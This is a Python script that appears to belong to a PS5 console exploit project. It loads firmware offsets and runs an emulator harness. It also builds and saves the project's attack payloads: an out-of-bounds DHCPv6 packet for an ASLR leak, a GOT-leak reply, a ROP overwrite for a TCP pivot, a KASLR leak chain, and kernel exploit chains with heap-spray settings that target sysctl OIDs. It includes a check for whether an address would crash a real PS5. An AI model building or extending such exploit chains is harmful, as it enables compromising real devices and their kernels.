#!/usr/bin/env python3
"""Wrapper that extracts firmware offsets and runs the C emulator."""
import argparse, json, os, struct, subprocess, sys

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from offsets import SCENET

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument('firmware', help='Firmware version (e.g. 2.00, 4.51, 13.20)')
    ap.add_argument('-v', '--verbose', action='count', default=0)
    ap.add_argument('--emu', default=None, help='Path to emu_scenet binary')
    ap.add_argument('--fault', default=None,
                    help='Inject error: <syscall>:<n> (e.g. read:2 fails 2nd read)')
    ap.add_argument('--clobber-r8', action='store_true',
                    help='Poison R8/R9 after syscalls (PS5 2.xx kernel behavior)')
    ap.add_argument('--cancel-test', nargs='?', const='aio', default=None,
                    choices=['aio', 'sendmsg'],
                    help='Replace stage_done with a cancel+sysctlbyname chain (aio or sendmsg)')
    args = ap.parse_args()

    fw = args.firmware
    if fw not in SCENET:
        print(f'Unknown firmware: {fw}')
        print(f'Available: {", ".join(sorted(SCENET.keys(), key=lambda x: float(x)))}')
        return 1

    sn = SCENET[fw]

    # Find the emulator binary
    emu = args.emu
    if not emu:
        script_dir = os.path.dirname(os.path.abspath(__file__))
        candidates = [
            os.path.join(script_dir, '..', 'emu_scenet'),
            os.path.join(script_dir, 'emu_scenet'),
            './emu_scenet',
        ]
        for c in candidates:
            if os.path.isfile(c) and os.access(c, os.X_OK):
                emu = c
                break
        if not emu:
            print('emu_scenet binary not found. Build with:')
            print('  cd tools/emu && make')
            return 1

    fw_dir = os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))),
                          'firmware', fw)
    if not os.path.isdir(fw_dir):
        print(f'Firmware directory not found: {fw_dir}')
        return 1

    # Build offset args
    cmd = [emu, fw_dir]
    if args.verbose >= 2:
        cmd.append('-vv')
    elif args.verbose >= 1:
        cmd.append('-v')

    # Pass offsets as key=value pairs
    offset_keys = [
        'buf_recv', 'data_start', 'timer_mgr', 'session_head',
        'build_request', 'sendnotif', 'got_memset', 'got_close',
        'dispatcher', 'pool_start', 'pool_end',
        'plt_memcpy', 'plt_socketex', 'plt_bind', 'plt_listen',
        'plt_accept', 'plt_ioctl', 'plt_read', 'plt_usleep',
        'plt_pthread_create', 'plt_pthread_join', 'plt_pthread_mutex_unlock',
        'signal_eventloop', 'thread_exit', 'sync_signal',
    ]
    for k in offset_keys:
        if k in sn:
            v = sn[k]
            if isinstance(v, int):
                cmd.append(f'{k}=0x{v:x}')

    # sync_obj_direct may not exist on all FWs
    if 'sync_obj_direct' in sn:
        cmd.append(f'sync_obj_direct=0x{sn["sync_obj_direct"]:x}')

    # Kernel offset for KASLR simulation
    from offsets import KERNEL
    if fw in KERNEL and 'rtmsg2_ret' in KERNEL[fw]:
        cmd.append(f'rtmsg2_ret=0x{KERNEL[fw]["rtmsg2_ret"]:x}')

    # LK offsets for KASLR leak chain interception
    from offsets import LK_WRAPPERS
    if fw in LK_WRAPPERS:
        lk = LK_WRAPPERS[fw]
        lk_keys = ['socket', 'write', 'read', 'close', 'pipe2', 'getpid',
                    'mmap', 'recvfrom', 'sendmsg', 'setsockopt', 'connect',
                    'sysctlbyname', 'kernel_dlsym', 'clean_syscall']
        for k in lk_keys:
            if k in lk:
                cmd.append(f'lk_{k}=0x{lk[k]:x}')

    if args.fault:
        cmd.append(f'--fault={args.fault}')
    if args.clobber_r8:
        cmd.append('--clobber-r8')

    # Pass relapse OID offsets for sysctl simulation
    try:
        from chains.relapse_offsets import RELAPSE_OFFSETS
        ro = RELAPSE_OFFSETS.get(fw)
        if ro and 'oid_a' in ro:
            oid_a = ro['oid_a']
            cmd.append(f'oid_a_kindByte3=0x{oid_a["kindByte3"]:x}')
            cmd.append(f'oid_a_deadSink=0x{oid_a["deadSink"]:x}')
            if 'arg1Value' in oid_a:
                cmd.append(f'oid_a_arg1Value=0x{oid_a["arg1Value"]:x}')
            if 'oid_writable_kind' in ro:
                cmd.append(f'writable_kind=0x{ro["oid_writable_kind"]:x}')
            if 'node_mutex' in ro:
                cmd.append(f'node_mutex=0x{ro["node_mutex"]:x}')
            # Validate node_mutex points to writable kernel memory
            if 'node_mutex' in ro:
                nm_rva = ro['node_mutex']
                kelf = os.path.join(fw_dir, 'x86_kernel.elf')
                if os.path.exists(kelf):
                    import struct as _st
                    with open(kelf, 'rb') as _kf:
                        _kd = _kf.read(1024)
                        _phoff = _st.unpack_from('<Q', _kd, 32)[0]
                        _phsz = _st.unpack_from('<H', _kd, 54)[0]
                        _phnum = _st.unpack_from('<H', _kd, 56)[0]
                        _kf.seek(0); _kd = _kf.read()
                    _kbase = None
                    for _i in range(_phnum):
                        _o = _phoff + _i * _phsz
                        if _st.unpack_from('<I', _kd, _o)[0] != 1: continue
                        _pv = _st.unpack_from('<Q', _kd, _o+16)[0]
                        _pms = _st.unpack_from('<Q', _kd, _o+40)[0]
                        _pf = _st.unpack_from('<I', _kd, _o+4)[0]
                        if _kbase is None: _kbase = _pv
                        if _pv <= _kbase + nm_rva < _pv + _pms:
                            if not (_pf & 2):
                                print(f'  *** WARNING: node_mutex 0x{nm_rva:x} is in '
                                      f'READ-ONLY segment! Will crash on real PS5. ***')
                            break
            # kernel binary determines flag behavior natively
            # For raw kernel dumps, pass the kernel base VA
            kelf = os.path.join(fw_dir, 'x86_kernel.elf')
            kbin = os.path.join(fw_dir, 'x86_kernel.bin')
            if not os.path.exists(kelf) and os.path.exists(kbin):
                # Raw dump — need to know the base. Read from KERNEL offsets
                # or use the standard non-KASLR base. For live dumps (13.20),
                # the base is firmware-specific.
                raw_bases = {'13.20': 0xffffffff8dcb0000, '13.60': 0xffffffff9e3f0000}
                if fw in raw_bases:
                    cmd.append(f'kernel_base=0x{raw_bases[fw]:x}')
    except ImportError:
        pass

    # Generate packet files for the emulator tests
    try:
        sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
        from poc import craft_oob_advertise, dhcp6_option, dhcp6_msg, DHCP6_ADVERTISE, DHCP6_REPLY
        import exploit as expl

        cid = b'\x00\x03\x00\x01' + b'\xde\xad\xbe\xef\xca\xfe'
        iaid = struct.pack('>I', 0x12345678)

        # oob_advertise for ASLR leak
        txid = b'\x11\x22\x33'
        oob_pkt = craft_oob_advertise(txid, cid, iaid)
        with open(os.path.join(fw_dir, 'oob_advertise.bin'), 'wb') as f:
            f.write(oob_pkt)

        # exploit Reply for GOT leak
        expl._load_exploit_offsets(fw)
        N = 0x800000000
        LC = 0x900000000
        LK = 0xA00000000
        reply_txid = b'\xaa\xbb\xcc'
        pkt, chunk_off, t2_cb_off, t2_arg_off, _, t2_preserve = \
            expl.craft_got_leak_direct(N, reply_txid, cid, iaid, msg_type=DHCP6_REPLY)
        with open(os.path.join(fw_dir, 'exploit_reply.bin'), 'wb') as f:
            f.write(bytes(pkt))

        # ROP overwrite for TCP pivot
        try:
            from rop import set_firmware, wrap
            set_firmware(fw)
            rop_pkt = expl.craft_rop_overwrite(
                N, LC, LK, chunk_off, t2_cb_off, t2_arg_off,
                reply_txid, cid, iaid, timer2_preserve=t2_preserve)
            with open(os.path.join(fw_dir, 'rop_overwrite.bin'), 'wb') as f:
                f.write(rop_pkt)
        except Exception as e2:
            print(f'Warning: could not generate rop_overwrite.bin: {e2}')

        # KASLR leak chain (delivered via TCP after pivot)
        try:
            from kaslr_leak import build_kaslr_leak
            BUF = N + sn['buf_recv']
            CONN_FD = BUF + 0x1000
            PAYLOAD_DEST = BUF + 0x40000
            kaslr_chain = build_kaslr_leak(N, LC, LK, BUF + 0x50, CONN_FD, PAYLOAD_DEST)
            kaslr_wrapped = wrap(kaslr_chain, BUF)
            with open(os.path.join(fw_dir, 'kaslr_leak.bin'), 'wb') as f:
                f.write(kaslr_wrapped)
        except Exception as e3:
            print(f'Warning: could not generate kaslr_leak.bin: {e3}')

        # Relapse bootstrap + stage_done chains
        try:
            from offsets import KERNEL
            from chains.relapse import build_chain_relapse, RELAPSE_OFFSETS
            from chains.relapse_stages import RelapseStageMixin
            import rop as _rop

            ko = KERNEL.get(fw)
            if fw in RELAPSE_OFFSETS and ko:
                kernel_base = 0xFFFFFFFF90000000
                bootstrap = build_chain_relapse(
                    N, LC, LK, PAYLOAD_DEST + 0x50, kernel_base, ko)
                bootstrap_wrapped = wrap(bootstrap, PAYLOAD_DEST)
                with open(os.path.join(fw_dir, 'relapse_bootstrap.bin'), 'wb') as f:
                    f.write(bootstrap_wrapped)

                buf_off = sn['buf_recv']
                CHAIN_B = N + buf_off + 0x41E90
                CONN_FD_LOC = N + _rop.N_OFF_CONN_FD

                class _Orch(RelapseStageMixin):
                    def __init__(self):
                        self.N = N; self.LC = LC; self.LK = LK
                        self.kbase = kernel_base; self.ro = RELAPSE_OFFSETS[fw]
                        self.tune = {'waiters':10,'requests':13,'churn_before':32,
                                     'churn_after':256,'sprays':64,'worker_blockers':24,
                                     'wait_timeout_us':10000,'spray_mode':'aio'}
                        self.BUF = BUF; self.CONN_FD_LOC = CONN_FD_LOC
                        self.SCRATCH = BUF + 0x2000; self.RELOAD_SIZE = 0xC000
                        self.CHAIN_A = N + buf_off + 0x7E90
                        self.CHAIN_B = CHAIN_B
                        self._next_dest = 'B'; self.fw = fw
                        self.diag = False; self.spray_fd = None
                    def _cur_dest(self):
                        return self.CHAIN_B if self._next_dest == 'B' else self.CHAIN_A
                    def _other_dest(self):
                        return self.CHAIN_A if self._next_dest == 'B' else self.CHAIN_B
                    def _reload_dest(self):
                        return self._other_dest()
                    def _new_rop(self, base_off=0x50):
                        dest = self._cur_dest()
                        return _rop.Rop(self.N, self.LC, self.LK, dest + base_off,
                                        conn_fd_loc=self.CONN_FD_LOC)
                o = _Orch()
                if args.cancel_test:
                    import struct as _st
                    o.diag = True
                    gids = _st.pack('<I', 0xAAAA0000)
                    if args.cancel_test == 'sendmsg':
                        o.tune['spray_mode'] = 'sendmsg'
                        o.spray_fd = 42
                        target_kaddr = kernel_base + RELAPSE_OFFSETS[fw]['oid_a']['kindByte3']
                        mutex_kaddr = kernel_base + RELAPSE_OFFSETS[fw]['node_mutex']
                        setup_chain = o.stage_setup_spray_socket()
                        setup_wrapped = wrap(setup_chain, CHAIN_B)
                        if len(setup_wrapped) <= 0xC000:
                            setup_wrapped = setup_wrapped.ljust(0xC000, b'\x00')
                        with open(os.path.join(fw_dir, 'spray_setup.bin'), 'wb') as f:
                            f.write(setup_wrapped)
                        test_chain = o.stage_cancel_spray_and_test(
                            gids, 0, o.spray_fd,
                            target_kaddr, mutex_kaddr,
                            'kern.smp.cpus', 13, 0x41414141)
                        print(f'  sendmsg cancel_test chain: {len(test_chain)}B')
                    else:
                        test_chain = o.stage_cancel_and_test(
                            gids, 0, 'kern.smp.cpus', 0x41414141)
                        print(f'  aio cancel_test chain: {len(test_chain)}B')
                    done_wrapped = wrap(test_chain, CHAIN_B)
                else:
                    done_chain = o.stage_done('EMU DONE')
                    done_wrapped = wrap(done_chain, CHAIN_B)
                if len(done_wrapped) <= 0xC000:
                    done_wrapped = done_wrapped.ljust(0xC000, b'\x00')
                with open(os.path.join(fw_dir, 'stage_done.bin'), 'wb') as f:
                    f.write(done_wrapped)
        except Exception as e4:
            if args.cancel_test:
                raise
            pass  # relapse offsets may not exist for all FWs
    except Exception as e:
        print(f'Warning: could not generate packet files: {e}')

    print(f'Running: {" ".join(cmd[:3])} ... ({len(cmd)-3} offsets)')
    return subprocess.call(cmd)

if __name__ == '__main__':
    sys.exit(main() or 0)
